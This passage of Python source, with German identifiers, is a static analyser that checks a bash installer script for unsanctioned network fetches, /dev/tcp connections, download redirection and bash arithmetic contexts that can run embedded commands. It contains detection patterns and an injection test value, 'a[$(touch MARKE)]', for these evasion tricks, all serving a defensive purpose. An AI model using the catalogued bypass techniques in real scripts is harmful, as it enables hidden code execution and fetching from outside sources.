    if netz_erlaubt:
        befunde += _b_hole_vertrag(baum, wo)
    return befunde


def _b_hole_vertrag(baum: ast.AST, wo: str) -> list[str]:
    """Das Python in b_hole ruft nur die Adresse aus sys.argv[1] ab (Request(url), urlopen(anfrage))."""
    befunde, zuweisungen = [], {}
    for k in ast.walk(baum):
        if isinstance(k, ast.Assign):
            for z in k.targets:
                for name in ([z] if isinstance(z, ast.Name) else getattr(z, "elts", [])):
                    if isinstance(name, ast.Name):
                        zuweisungen.setdefault(name.id, []).append(ast.unparse(k.value))
        if isinstance(k, (ast.AugAssign, ast.AnnAssign, ast.NamedExpr)):
            ziel = getattr(k, "target", None)
            if isinstance(ziel, ast.Name):
                zuweisungen.setdefault(ziel.id, []).append("verändert")
        if isinstance(k, (ast.With, ast.For)):
            for z in ast.walk(k.items[0].optional_vars if isinstance(k, ast.With) and k.items[0].optional_vars else k.target if isinstance(k, ast.For) else ast.Pass()):
                if isinstance(z, ast.Name) and z.id in ("url", "anfrage"):
                    zuweisungen.setdefault(z.id, []).append("verändert")
    if zuweisungen.get("url") != ["sys.argv[1:5]"]:
        befunde.append(f"{wo}: url stammt nicht nur aus sys.argv[1] ({zuweisungen.get('url')})")
    if zuweisungen.get("anfrage") != ["urllib.request.Request(url, headers={'User-Agent': 'visbox-installer/1'})"]:
        befunde.append(f"{wo}: anfrage ist nicht Request(url, …) ({zuweisungen.get('anfrage')})")
    abrufe = [k for k in ast.walk(baum) if isinstance(k, ast.Call)
              and (ast.unparse(k.func).endswith("urlopen") or ast.unparse(k.func).endswith("Request")
                   or ast.unparse(k.func).endswith("build_opener") or ast.unparse(k.func).endswith("urlretrieve"))]
    gesehen = sorted(ast.unparse(k) for k in abrufe)
    soll = sorted(["urllib.request.Request(url, headers={'User-Agent': 'visbox-installer/1'})",
                   "urllib.request.urlopen(anfrage, timeout=frist)"])
    if gesehen != soll:
        befunde.append(f"{wo}: Abrufe im Python sind nicht genau Request(url) und urlopen(anfrage): {gesehen}")
    return befunde


def _anforderungen_befunde(text: str, wo: str) -> list[str]:
    """Eine pip-Anforderungsliste lenkt pip nicht um: keine Adresse, keine Index- oder Link-Option."""
    befunde = []
    for zeile in text.splitlines():
        z = zeile.strip()
        if not z or z.startswith("#"):
            continue
        if re.search(r"(?i)[a-z0-9+.\-]+:[/\\]{2}|@|\bgit\+", z):
            befunde.append(f"{wo}: Adresse oder Direktverweis in der Anforderung ({z[:60]})")
        for wort in z.split():
            if wort.startswith("-") and not wort.startswith("--hash=sha256:") and wort != "\\":
                befunde.append(f"{wo}: Option {wort} in der Anforderung")
        if not z.startswith("-") and not re.match(r"^[A-Za-z0-9_.\-]+==[A-Za-z0-9_.+!\-]+(\s|$)", z):
            befunde.append(f"{wo}: Zeile ohne feste Fassung ({z[:60]})")
    return befunde


def _tabelle_befunde(text: str, erlaubt) -> tuple[list[str], set[str]]:
    """Die eine feste Liste (Here-Dokument TABELLE): jede Adresse darin wird hier selbst gelesen."""
    befunde, hosts = [], set()
    for nr, zeile in enumerate(text.splitlines(), 1):
        if not zeile or zeile.startswith("#"):
            continue
        f = zeile.split("|")
        if f[0] == "F":
            if len(f) != 6:
                befunde.append(f"TABELLE Zeile {nr}: F-Zeile ohne fünf Felder")
                continue
            if f[3] != f[3].strip() or not f[3]:
                befunde.append(f"TABELLE Zeile {nr}: Adresse mit Leerraum")
            grund = adresse_rot(f[3], erlaubt)
            if grund:
                befunde.append(f"TABELLE Zeile {nr}: {f[3]}: {grund}")
            if not re.fullmatch(r"[0-9a-f]{64}", f[4]):
                befunde.append(f"TABELLE Zeile {nr}: keine SHA-256")
        elif f[0] != "B":
            befunde.append(f"TABELLE Zeile {nr}: Zeilenart {f[0]!r}")
        for teil in f:
            for url in adressen_im_wort(teil):
                grund = adresse_rot(url, erlaubt)
                if grund:
                    befunde.append(f"TABELLE Zeile {nr}: {url}: {grund}")
                else:
                    hosts.add(urllib.parse.urlsplit(url).hostname)
    return befunde, hosts


#: Die Kette von der festen Liste bis zum Abruf. Jede dieser Zeilen muss genau so im Skript stehen, und
#: keine andere Zeile weist den Gliedern der Kette (adresse, B_DATEIEN, url, f in b_lade) etwas zu.
ANKER = {
    "b_tabelle liest nur die Tabelle oder die Prüfnahtstelle": [
        'if [ -n "${VISBOX_BAUSTEINE_TABELLE:-}" ]; then cat -- "$VISBOX_BAUSTEINE_TABELLE"; return; fi',
        "cat <<'TABELLE'"],
    "b_lade füllt B_DATEIEN nur aus der Tabelle": [
        "done < <(b_tabelle)", "IFS='|' read -ra f <<< \"$zeile\"",
        "B_DATEIEN[${f[1]}]+=\"${f[2]}|${f[3]}|${f[4]}|${f[5]}\"$'\\n' ;;"],
    "b_datei_zeilen gibt nur B_DATEIEN aus": [
        "b_datei_zeilen() { local z; while IFS= read -r z; do [ -n \"$z\" ] && printf '%s\\n' \"$z\"; "
        "done <<< \"${B_DATEIEN[$1]:-}\"; }"],
    "b_hole ruft nur $1 ab": [
        'local url="$1" ziel="$2" soll="$3" rc=0 err',
        '"$python" - "$url" "$ziel.teil" "$ziel" "$soll" 2>"$err" <<\'PY\' &'],
}
_KETTE = {
    "adresse": {
        "IFS='|' read -r datei adresse summe name <<< \"$(b_datei_zeilen blender | head -n1)\"",
        "while IFS='|' read -r datei adresse summe name; do"},
    "B_DATEIEN": {"B_DATEIEN[${f[1]}]+=\"${f[2]}|${f[3]}|${f[4]}|${f[5]}\"$'\\n' ;;"},
    "url": {'local url="$1" ziel="$2" soll="$3" rc=0 err'},
}


def _code_zeilen(text: str) -> list[str]:
    """Die Zeilen des Skripts ohne die Körper der Here-Dokumente (die sind Daten oder Python)."""
    aus, ende = [], None
    for z in text.splitlines():
        if ende is not None:
            aus.append("")
            if z.strip() == ende:
                ende = None
            continue
        aus.append(z.strip())
        m = re.search(r"<<-?\s*['\"]?([A-Za-z_]\w*)['\"]?", z.split("#")[0] if not z.lstrip().startswith("#") else "")
        if m:
            ende = m.group(1)
    return aus


_BASH_EINGEBAUT = set("""alias bg bind break builtin caller cd command compgen complete compopt continue declare dirs
disown echo enable eval exec exit export false fc fg getopts hash help history jobs kill let local logout mapfile
popd printf pushd pwd read readarray readonly return set shift shopt source suspend test times trap true type
typeset ulimit umask unalias unset wait [ [[ if then else elif fi case esac for while until do done in function
select time coproc""".split())
#: Funktionen der Kette von der festen Liste bis zum Abruf: jede genau einmal definiert.
KETTEN_FUNKTIONEN = ("b_tabelle", "b_lade", "b_datei_zeilen", "b_hole", "b_blender", "b_himmel", "b_material")


def funktions_namen(text: str) -> list[str]:
    """Jede Funktionsdefinition im Skript (``name() {`` und ``function name``), ohne Here-Dokumente."""
    namen = []
    for z in _code_zeilen(text):
        if z.startswith("#"):
            continue
        for m in re.finditer(r"(?:^|[;&|{(]\s*)(?:function\s+([^\s(){};|&<>]+)|([^\s(){};|&<>=\"'$]+)\s*\(\s*\))", z):
            namen.append(m.group(1) or m.group(2))
    return namen


def _funktions_befunde(text: str) -> list[str]:
    """Keine Funktion verdeckt einen Befehl (cat, read, printf …), jede Kettenfunktion gibt es genau einmal."""
    import shutil
    befunde, namen = [], funktions_namen(text)
    for name in namen:
        if name in _BASH_EINGEBAUT or shutil.which(name) or name in ABRUFER | NETZBEFEHLE | UMWEGE:
            befunde.append(f"Funktion {name} verdeckt einen Befehl gleichen Namens")
    for name in KETTEN_FUNKTIONEN:
        if namen.count(name) != 1:
            befunde.append(f"Kette der festen Liste: Funktion {name} ist {namen.count(name)}-mal definiert")
    return befunde


def _kette_befunde(text: str) -> list[str]:
    befunde = _funktions_befunde(text)
    zeilen = _code_zeilen(text)
    for zweck, anker in ANKER.items():
        for a in anker:
            if a not in zeilen:
                befunde.append(f"Kette der festen Liste: «{a}» fehlt ({zweck})")
    for name, erlaubt in _KETTE.items():
        muster = re.compile(
            rf"(?<![\w$]){name}(\[[^\]]*\])?\+?=|\bread\b[^;&|\n]*\s{name}\b|printf\s+-v\s*{name}\b|"
            rf"(mapfile|readarray)\b[^;&|\n]*\b{name}\b|\bfor\s+{name}\b|\bgetopts\b[^;&|\n]*\b{name}\b|"
            rf"\b(declare|typeset|local|export|readonly)\b[^;&|\n]*-n[^;&|\n]*\b{name}\b|"
            rf"\b(declare|typeset|local|export|readonly)\b[^;&|\n]*\b\w+=\S*\b{name}\b")
        for z in zeilen:
            if z.startswith("#"):
                continue
            if muster.search(z) and z not in erlaubt:
                befunde.append(f"Kette der festen Liste: {name} wird ausserhalb der Kette gesetzt («{z[:90]}»)")
    # Jede while-Schleife, die adresse liest, liest aus b_datei_zeilen
    for nr, z in enumerate(zeilen):
        if z == "while IFS='|' read -r datei adresse summe name; do":
            tiefe, j = 0, nr + 1
            while j < len(zeilen):
                w = zeilen[j]
                if re.match(r"^(while|until|for)\b", w) or re.search(r"\bwhile\b.*;\s*do$", w):
                    tiefe += 1
                if w.startswith("done"):
                    if tiefe == 0:
                        break
                    tiefe -= 1
                j += 1
            if j >= len(zeilen) or not re.fullmatch(r"done < <\(b_datei_zeilen [a-z]+\)", zeilen[j]):
                befunde.append(f"Kette der festen Liste: die Schleife ab Zeile {nr + 1} liest adresse nicht aus b_datei_zeilen")
    return befunde


def _abrufer_befunde(cmd: Befehl, name: str, lesung: Lesung, erlaubt) -> list[str]:
    befunde, args, i = [], cmd.woerter[1:], 0
    if not any(not a.wort.startswith("-") for a in args):
        befunde.append(f"{name} ohne feste Adresse")
    while i < len(args):
        a = args[i]
        roh = zurueck(a.wort, lesung)
        if MARKE_AUF in a.wort or a.glob:
            befunde.append(f"{name}: Argument «{a.roh}» steht erst zur Laufzeit fest")
        elif a.wort in _ABRUF_MIT_DATEI:
            i += 2
            continue
        elif a.wort.startswith("-"):
            if a.wort not in _ABRUF_SCHALTER and not _ABRUF_SCHALTER_KURZ.match(a.wort):
                befunde.append(f"{name}: Option «{a.roh}» ist nicht erlaubt")
        else:
            grund = adresse_rot(a.wort, erlaubt)
            if grund:
                befunde.append(f"{name}: «{roh}»: {grund}")
        i += 1
    return befunde


def _interpreter_befunde(cmd: Befehl, lesung: Lesung) -> list[str]:
    befunde, args = [], cmd.woerter[1:]
    roh = [zurueck(a.wort, lesung) for a in args]
    i = 0
    while i < len(args) and args[i].wort in ("-I", "-s", "-E", "-B", "-u", "-S"):
        i += 1
    rest = args[i:]
    if not rest:
        return [f"Python ohne -m, -c oder - ({cmd.woerter[0].roh})"]
    erstes = rest[0].wort
    if erstes in ("--version", "-V"):
        return []
    if erstes == "-m":
        modul = rest[1].wort if len(rest) > 1 else ""
        if modul == "venv":
            return []
        if modul == "aiimaging.bausteine" and "-I" in [x.wort for x in args[:i]] \
                and [x.wort for x in rest[2:]] in ([], ["--zeigen"]):
            return []   # A1229 R2: die Bausteine holt Visbox selbst, nur aus seiner festen Tabelle
        if modul != "pip":
            return [f"Python startet das Modul {modul or '(keins)'}"]
        pip = rest[2:]
        j = 0
        while j < len(pip):
            w, r = pip[j].wort, zurueck(pip[j].wort, lesung)
            if w in ("install", "--version") or w in _PIP_SCHALTER:
                j += 1
                continue
            if w == "-r" and j + 1 < len(pip) and zurueck(pip[j + 1].wort, lesung) in _PIP_DATEIEN:
                j += 2
                continue
            if r in _PIP_PAKETE:
                j += 1
                continue
            befunde.append(f"pip: Argument «{pip[j].roh}» ist nicht erlaubt")
            j += 1
        return befunde
    if erstes == "-c":
        if len(rest) < 2 or MARKE_AUF in rest[1].wort:
            return ["Python -c mit Code, der erst zur Laufzeit feststeht"]
        return _py_befunde(rest[1].wort, False, "Python -c")
    if erstes == "-":
        stdin = [z for op, z in cmd.umleitungen if op in ("<<", "<<-")]
        if len(stdin) != 1:
            return ["Python liest Code von der Standardeingabe, aber nicht aus einem Here-Dokument"]
        doks = [h for h in lesung.heredocs if h.begrenzer == stdin[0].wort and h.gequotet]
        if not doks:
            return ["Python liest Code aus einem Here-Dokument mit Erweiterungen"]
        netz = cmd.funktion == "b_hole" and roh[:2] == ["-", "$url"] and \
            zurueck(cmd.woerter[0].wort, lesung) == "$python"
        # das Here-Dokument dieses Befehls: das erste mit diesem Begrenzer nach dem Befehl
        nach = [h for h in doks if h.start >= cmd.woerter[0].start]
        dok = nach[0] if nach else doks[0]
        return _py_befunde(dok.koerper, netz, f"Python in {cmd.funktion or 'Skript'}")
    return [f"Python startet «{rest[0].roh}» statt -m, -c oder -"]


def skript_befunde(text: str, erlaubt=ERLAUBTE_HOSTS, *, kette: bool = True) -> list[str]:
    """Alle roten Befunde im Shell-Text, gelesen wie bash. Leer heisst grün."""
    try:
        lesung = lies_shell(text)
    except Unlesbar as e:
        return [f"Skript nicht nach Shell-Regeln lesbar: {e}"]
    befunde: list[str] = []
    # 1 · jedes Wort: Adressen nach Shell-Regeln
    for t in lesung.tokens + lesung.datenwoerter:
        if not isinstance(t, Wort):
            continue
        for url in adressen_im_wort(t.wort):
            grund = adresse_rot(url, erlaubt)
            if not grund and t.glob and re.search(r"[*?\[{}]", url):
                grund = "Glob- oder Klammerzeichen in der Adresse (bash kann sie zur Laufzeit ändern)"
            if grund:
                befunde.append(f"«{t.roh}»: {grund}")
        if re.search(r"/dev/(tcp|udp)/", t.wort):
            befunde.append(f"«{t.roh}»: Verbindung über /dev/tcp oder /dev/udp")
        m = re.match(r"^([A-Za-z_][A-Za-z0-9_]*)(\[[^\]]*\])?\+?=", t.wort)
        if (m and _VERBOTENE_NAMEN.match(m.group(1))) or _VERBOTENE_NAMEN.match(t.wort):
            befunde.append(f"«{t.roh}»: setzt eine Umgebung, die Abrufe umlenkt")
    # 2 · Here-Dokumente: Verbraucher und Inhalt
    for cmd in befehle(lesung):
        for z in cmd.zuweisungen:
            m = re.match(r"^([A-Za-z_][A-Za-z0-9_]*)", z.wort)
            if m and _VERBOTENE_NAMEN.match(m.group(1)):
                befunde.append(f"«{z.roh}»: setzt eine Umgebung, die Abrufe umlenkt")
        if not cmd.woerter:
            continue
        kopf = cmd.woerter[0]
        roh_kopf = zurueck(kopf.wort, lesung)
        name = kopf.wort.rsplit("/", 1)[-1]
        args = [a.wort for a in cmd.woerter[1:]]
        heredoc_ziele = [z.wort for op, z in cmd.umleitungen if op in ("<<", "<<-") and z is not None]
        for op, z in cmd.umleitungen:
            if z is not None and re.search(r"/dev/(tcp|udp)/", z.wort):
                befunde.append(f"Umleitung nach {z.roh}: Netzverbindung")
        if MARKE_AUF in kopf.wort or kopf.glob:
            if roh_kopf in INTERPRETER_VARIABLEN:
                befunde += _interpreter_befunde(cmd, lesung)
            elif roh_kopf in VISBOX_VARIABLEN and args == ["--version"]:
                pass
            else:
                befunde.append(f"Befehl aus einer Variable oder Erweiterung: «{kopf.roh}»")
            continue
        if re.match(r"^python(\d(\.\d+)?)?$", name):
            befunde += _interpreter_befunde(cmd, lesung)
            continue
        if name in ABRUFER:
            befunde += _abrufer_befunde(cmd, name, lesung, erlaubt)
        elif name == "ollama":
            if args != ["list"]:
                befunde.append(f"ollama {' '.join(args)}: Abruf")
        elif name in NETZBEFEHLE:
            befunde.append(f"Netzbefehl «{name}»")
        elif name == "exec" and not cmd.funktion and not cmd.umleitungen and not cmd.zuweisungen \
                and tuple(w.roh for w in cmd.woerter[1:]) in ERLAUBTE_EXEC:
            # A1232 R2: das Skript wird selbst zum Modulprozess (Ausgang und Signale gehen durch)
            ort = _exec_ort_befund(lesung, kopf)
            if ort:
                befunde.append(f"Umweg «exec» an einer Stelle, die das Skript nicht braucht: {ort}")
        elif name in UMWEGE:
            befunde.append(f"Umweg «{name}» führt Text als Befehl aus")
        elif name == "command" and args[:1] != ["-v"]:
            befunde.append("«command» ohne -v schiebt einen Befehl vor")
        elif name == "trap" and args and not re.fullmatch(r"-|[A-Za-z_][A-Za-z0-9_]*", args[0]):
            befunde.append(f"trap führt Text aus: «{cmd.woerter[1].roh}»")
        elif name in ("awk", "gawk", "mawk", "nawk") and any(
                re.search(r"system|getline|\||/inet", a) for a in args):
            befunde.append("awk mit system, getline, Pipe oder /inet")
        elif name == "sed" and not all(a == "-n" or re.fullmatch(r"\d+(,\d+)?p", a) or a.startswith(MARKE_AUF)
                                       for a in args):
            befunde.append(f"sed mit Skript ausserhalb von «N,Mp»: {args}")
        elif name == "b_hole":
            if cmd.funktion in ("b_blender", "b_himmel", "b_material") and \
                    args[:1] and zurueck(args[0], lesung) == "$adresse":
                pass
            else:
                befunde.append(f"b_hole mit «{cmd.woerter[1].roh if len(cmd.woerter) > 1 else ''}» "
                               "statt der Adresse aus der festen Liste")
        if heredoc_ziele and not (name == "cat" or MARKE_AUF in kopf.wort or re.match(r"^python", name)):
            befunde.append(f"Here-Dokument an «{kopf.roh}»")
    # 3 · Here-Dokumente selbst
    tabellen = [h for h in lesung.heredocs if h.begrenzer == "TABELLE"]
    for h in lesung.heredocs:
        if h.begrenzer == "TABELLE":
            if not h.gequotet:
                befunde.append("TABELLE ist nicht gequotet (Erweiterungen möglich)")
            b, _ = _tabelle_befunde(h.koerper, erlaubt)
            befunde += b
        elif h.begrenzer == "IFCANFORDERUNGEN":
            if not h.gequotet:
                befunde.append("IFCANFORDERUNGEN ist nicht gequotet")
            befunde += _anforderungen_befunde(h.koerper, "IFCANFORDERUNGEN")
        elif h.begrenzer == "PY":
            if not h.gequotet:
                befunde.append("ein Python-Here-Dokument ist nicht gequotet")
            for url in re.findall(r"(?i)[a-z][a-z0-9+.\-]*:[/\\]{2}\S*", h.koerper):
                befunde.append(f"Adresse im Python-Here-Dokument: {url}")
        else:
            befunde.append(f"unbekanntes Here-Dokument {h.begrenzer}")
            for url in adressen_im_wort(h.koerper):
                grund = adresse_rot(url, erlaubt)
                if grund:
                    befunde.append(f"Here-Dokument {h.begrenzer}: {url}: {grund}")
    if kette:
        if len(tabellen) != 1:
            befunde.append(f"genau eine feste Liste (TABELLE) erwartet, gefunden {len(tabellen)}")
        befunde += _kette_befunde(text)
    return befunde


def genannte_hosts(text: str, erlaubt=ERLAUBTE_HOSTS) -> set[str]:
    """Alle Hosts, die das Skript nach Shell-Regeln nennt (Wörter und feste Liste)."""
    lesung = lies_shell(text)
    hosts = set()
    for t in lesung.tokens + lesung.datenwoerter:
        if isinstance(t, Wort):
            for url in adressen_im_wort(t.wort):
                try:
                    hosts.add(urllib.parse.urlsplit(url).hostname or "")
                except ValueError:
                    hosts.add("")
    for h in lesung.heredocs:
        if h.begrenzer == "TABELLE":
            hosts |= _tabelle_befunde(h.koerper, erlaubt)[1]
    return hosts


def fremde_woerter(text: str, erlaubt=ERLAUBTE_HOSTS) -> list[str]:
    """Rohtext jedes Worts mit einer Adresse, die nach Shell-Regeln nicht an einen erlaubten Host geht."""
    try:
        lesung = lies_shell(text)
    except Unlesbar:
        return [text]
    aus = []
    for t in lesung.tokens + lesung.datenwoerter:
        if isinstance(t, Wort) and any(adresse_rot(u, erlaubt) for u in adressen_im_wort(t.wort)):
            aus.append(t.roh)
    return aus


# =========================================================================== Erlaubnisliste (A1229 Runde 2)
# G-A1229 R1 zeigte: eine Sperrliste (ABRUFER, NETZBEFEHLE, UMWEGE) findet nur die Umwege, die sie kennt
# (Interpreter-Variable umbelegt, find -exec, Lader, mapfile -C, .curlrc, pip.conf, Proxy-Name zur
# Laufzeit). Seit Runde 2 enthält das Skript keinen Netzbefehl mehr, und ``erlaubnis_befunde`` prüft es
# umgekehrt: grün ist nur, was in den festen Listen der A1178-Probe steht, alles andere ist rot.

#: Ausdrücke in ``${…}``, die etwas setzen, umlenken oder Text als Code lesen.
_PARAM_SETZT = re.compile(r"^#?[A-Za-z_][A-Za-z0-9_]*(\[[^\]]*\])?:?=")
_PARAM_INDEX = re.compile(r"^#?[A-Za-z_][A-Za-z0-9_]*\[([^\]]*)\]")
_ZUWEISUNG = re.compile(r"^([A-Za-z_][A-Za-z0-9_]*)(\[[^\]]*\])?(\+?=)")


@dataclass(frozen=True)
class Erlaubnis:
    """Die festen Listen, gegen die ``erlaubnis_befunde`` das Skript liest (genannt in der A1178-Probe)."""
    befehle: frozenset            # einfache Befehle und Eingebaute, die keinen Text als Code ausführen
    funktionen: frozenset         # die Funktionen, die das Skript selbst definiert
    aufrufe: dict                 # Befehlswort (roh) -> Menge der erlaubten Argumentlisten (roh), genau
    nur_in: dict                  # Befehlswort (roh) -> Funktion, in der es allein stehen darf
    argumente: dict               # Befehl -> Menge der erlaubten Argumentlisten (roh), genau
    namen: frozenset              # Variablen, die das Skript setzen darf
    anker: dict                   # Variable -> die einzigen Zeilen (roh), die sie setzen dürfen
    umleitungen: frozenset        # (Operator, Ziel roh)


def _wort_befunde(t: Wort, lesung: Lesung) -> list[str]:
    aus = []
    if t.roh.startswith(("<(", ">(")):
        aus.append(f"«{t.roh}»: Prozessersetzung")
    for i in [int(m) for m in re.findall(f"{MARKE_AUF}(\\d+){MARKE_ZU}", t.wort)]:
        e = lesung.ausdruecke[i]
        if e.startswith(("$((", "$[")) or e.startswith("((") or e.startswith("$((("):
            aus.append(f"«{e}»: Arithmetik (wertet Text als Code aus)")
        elif e.startswith("`"):
            aus.append(f"«{e}»: Backticks")
        elif e.startswith("${"):
            innen = e[2:-1]
            if innen.startswith("!"):
                aus.append(f"«{e}»: indirekte Erweiterung")
            if _PARAM_SETZT.match(innen):
                aus.append(f"«{e}»: Erweiterung setzt eine Variable")
            if re.search(r"@[A-Za-z]$", innen):
                aus.append(f"«{e}»: Umformung mit @ (kann Text als Code lesen)")
            m = _PARAM_INDEX.match(innen)
            if m and not re.fullmatch(r"[0-9]+|@|\*", m.group(1)):
                aus.append(f"«{e}»: Feldindex ist Arithmetik")
    return aus


# --------------------------------------------------------------------------- A1233: arithmetischer Kontext
#
# G-A1229 R2 Mangel 1: ``${v:$d}`` wertet Versatz und Länge als Rechnung aus; steht im Wert ein Feldzugriff
# ``v[$(befehl)]``, führt bash den Befehl aus. A1233 schliesst nicht den Fall, sondern die Klasse: jede
# Stelle, an der bash einen Wert als Rechnung auswertet, ist rot, ausser den festen Formen, die das Skript
# braucht. Welche Formen auswerten, ist mit echtem bash gemessen (anhang/20261219-A1233/bash-klasse-ausgabe.txt,
# Wert ``d='a[$(touch MARKE)]'``): Teilwort ``${x:…}``, Feldindex ``${a[…]}``, ``${#a[…]}``, ``a[…]=``,
# ``([…]=…)``, ``$((…))``, ``$[…]``, ``((…))``, ``for ((…))``, ``let``, ``declare/typeset/local -i``,
# ``[[ … -eq … ]]`` und ``[[ -v … ]]``, ``[ -v … ]``, ``read``/``printf -v``/``unset``/``declare`` mit einem
# Namen, der erst zur Laufzeit feststeht, ``declare -n``, ``${!x}`` und Zuweisungen an RANDOM, SRANDOM,
# OPTIND, HISTCMD. Harmlos gemessen (nicht rot): ``[ "$d" -eq 1 ]``, ``test -gt``, ``shift/exit/return/break
# "$d"``, ``printf %d "$d"``, ``export "$d"``, ``mapfile -O``, ``${#v}``, ``${#a[@]}``, ``${v:-$d}``.

#: Operatoren, die eine Parameter-Erweiterung tragen darf (keiner davon rechnet). ``${name:…}`` ist nur als
#: ``${name:-…}`` erlaubt; jede andere Form nach dem Doppelpunkt ist ein Teilwort mit Rechnung.
_PARAM_NAME = re.compile(r"[A-Za-z_][A-Za-z0-9_]*|[0-9]+|[@*#?$!\-]")
_PARAM_OPS = (":-", "##", "#", "%%", "%", "//", "/")
#: Feldindex nur als Zahlen-Literal, ``@`` oder ``*``.
_FELD_LITERAL = re.compile(r"[0-9]+|@|\*")
#: ``${#…}`` nur in diesen festen Formen (das Skript braucht genau diese eine).
ERLAUBTE_LAENGEN = frozenset({"${#ordner[@]}"})
#: Variablen, deren Zuweisung bash als Rechnung auswertet (gemessen).
ARITH_VARIABLEN = frozenset({"RANDOM", "SRANDOM", "OPTIND", "HISTCMD"})
_VERGLEICHE = frozenset({"-eq", "-ne", "-lt", "-le", "-gt", "-ge"})
_DEKLARATION = frozenset({"declare", "typeset", "local", "export", "readonly"})
_NAME = re.compile(r"[A-Za-z_][A-Za-z0-9_]*")
_FELD_WORT = re.compile(r"^([A-Za-z_][A-Za-z0-9_]*)\[(.*)\](\+?=.*)?$", re.S)
_FELD_DATEN = re.compile(r"^\[(.*)\]\+?=", re.S)


def _verschachtelt_befunde(text: str) -> list[str]:
    """Erweiterungen im Operanden einer Parameter-Erweiterung (``${x:-${v:$d}}``), fail-closed gelesen."""
    aus, i = [], 0
    try:
        while i < len(text):
            if text[i] == "\\":
                i += 2
                continue
            if text.startswith("$((", i) or text.startswith("$[", i):
                aus.append(f"«{text}»: Arithmetik in einer Erweiterung")
                i += 2
                continue
            if text.startswith("${", i):
                j = _klammer_ende(text, i + 2, "{", "}")
                aus += _param_befunde(text[i:j + 1])
                i = j + 1
                continue
            if text.startswith("$(", i):   # Code: wird als Befehl eigens gelesen, seine Erweiterungen auch
                i = _klammer_ende(text, i + 2, "(", ")") + 1
                continue
            i += 1
    except Unlesbar as ex:
        aus.append(f"«{text}»: nicht lesbar ({ex})")
    return aus


def _param_befunde(ausdruck: str) -> list[str]:
    """``${…}`` gegen die Erlaubnis: Name, Feldindex nur Literal, Operator nur :- # ## % %% / //, Länge nur
    aus der festen Liste; verschachtelte Erweiterungen ebenso. Leer heisst: keine Rechnung."""
    innen = ausdruck[2:-1]
    if innen.startswith("#") and len(innen) > 1:
        if ausdruck in ERLAUBTE_LAENGEN:
            return []
        return [f"«{ausdruck}»: Länge ${{#…}} nicht in der festen Liste (ein Feldindex darin ist Rechnung)"]
    m = _PARAM_NAME.match(innen)
    if not m:
        return [f"«{ausdruck}»: Parameter-Erweiterung ohne lesbaren Namen"]
    rest = innen[m.end():]
    aus: list[str] = []
    if rest.startswith("["):
        try:
            j = _klammer_ende(rest, 1, "[", "]")
        except Unlesbar:
            return [f"«{ausdruck}»: Feldindex nicht lesbar"]
        if not _FELD_LITERAL.fullmatch(rest[1:j]):
            aus.append(f"«{ausdruck}»: Feldindex ist Rechnung (nur Zahlen-Literal, @ oder *)")
        rest = rest[j + 1:]
    if rest:
        op = next((o for o in _PARAM_OPS if rest.startswith(o)), None)
        if op is None:
            if rest.startswith(":"):
                aus.append(f"«{ausdruck}»: Teilwort-Erweiterung wertet Versatz und Länge als Rechnung aus "
                           "(erlaubt ist nur ${name:-…})")
            else:
                aus.append(f"«{ausdruck}»: Operator nicht in der Erlaubnisliste (:- # ## % %% / //)")
        else:
            aus += _verschachtelt_befunde(rest[len(op):])
    return aus


def _name_rot(wort: str) -> bool:
    """Ein Name, den ein Befehl als Variable nimmt, ist nur als festes, einfaches Wort erlaubt."""
    return not _NAME.fullmatch(wort.split("=", 1)[0])


def arithmetik_befunde(lesung: Lesung) -> list[str]:
    """A1233: jede Stelle, an der bash einen Wert als Rechnung auswerten kann (Klasse «arithmetischer
    Kontext»). Leer heisst: keine. Fail-closed: was nicht sicher als harmlos gelesen ist, ist rot."""
    aus: list[str] = []
    for e in lesung.ausdruecke:
        if e.startswith(("$((", "$[")):
            aus.append(f"«{e}»: Arithmetik wertet Text als Code aus")
        elif e.startswith("${"):
            aus += _param_befunde(e)
    toks = lesung.tokens
    for i, t in enumerate(toks):
        if isinstance(t, Op):
            if t.op == "(" and i + 1 < len(toks) and isinstance(toks[i + 1], Op) and toks[i + 1].op == "(":
                aus.append("«((»: Arithmetik-Befehl oder for ((…)) wertet als Rechnung aus")
            continue
        if t.roh == "[[":
            j, innen = i + 1, []
            while j < len(toks) and not (isinstance(toks[j], Wort) and toks[j].roh == "]]"):
                if isinstance(toks[j], Wort):
                    innen.append(toks[j].wort)
                j += 1
            arg = sorted(set(innen) & (_VERGLEICHE | {"-v"}))
            aus.append(f"«[[ … {' '.join(arg)} ]]»: [[ ]] wertet Vergleiche{' und -v' if '-v' in arg else ''} "
                       "als Rechnung aus" if arg else "«[[»: [[ ]] kann Operanden als Rechnung auswerten")
    for t in [x for x in toks if isinstance(x, Wort)] + list(lesung.datenwoerter):
        m = _FELD_WORT.match(t.wort)
        if m and not _FELD_LITERAL.fullmatch(m.group(2)):
            aus.append(f"«{t.roh}»: Feldindex ist Rechnung")
    for t in lesung.datenwoerter:
        m = _FELD_DATEN.match(t.wort)
        if m and not _FELD_LITERAL.fullmatch(m.group(1)):
            aus.append(f"«{t.roh}»: Feldindex in der Feldliste ist Rechnung")
    for cmd in befehle(lesung):
        for z in cmd.zuweisungen:
            if z.wort.split("=", 1)[0].rstrip("+") in ARITH_VARIABLEN:
                aus.append(f"«{z.roh}»: Zuweisung an diese Variable wertet als Rechnung aus")
        woerter = list(cmd.woerter)
        while woerter and woerter[0].wort in ("command", "builtin"):
            woerter = woerter[1:]
        if not woerter:
            continue
        kopf, args = woerter[0].wort, [w.wort for w in woerter[1:]]
        roh = " ".join(w.roh for w in woerter)
        if kopf == "let":
            aus.append(f"«{roh}»: let wertet als Rechnung aus")
        elif kopf in _DEKLARATION:
            for a in args:
                if a[:1] in "-+":
                    if re.search(r"[in]", a[1:]):
                        aus.append(f"«{roh}»: {a} macht Zuweisungen zur Rechnung bzw. zur Namensreferenz")
                elif _name_rot(a):
                    aus.append(f"«{roh}»: Name erst zur Laufzeit oder mit Feldindex (Rechnung)")
                elif a.split("=", 1)[0] in ARITH_VARIABLEN and "=" in a:
                    aus.append(f"«{roh}»: Zuweisung an diese Variable wertet als Rechnung aus")
        elif kopf in ("[", "test") and "-v" in args:
            aus.append(f"«{roh}»: -v liest den Feldindex eines Namens als Rechnung")
        elif kopf in ("read", "unset"):
            for a in args:
                if a[:1] != "-" and _name_rot(a):
                    aus.append(f"«{roh}»: Name erst zur Laufzeit oder mit Feldindex (Rechnung)")
        elif kopf == "printf":
            for k, a in enumerate(args[:-1]):
                if a == "-v" and _name_rot(args[k + 1]):
                    aus.append(f"«{roh}»: printf -v mit einem Namen erst zur Laufzeit (Rechnung)")
    return aus


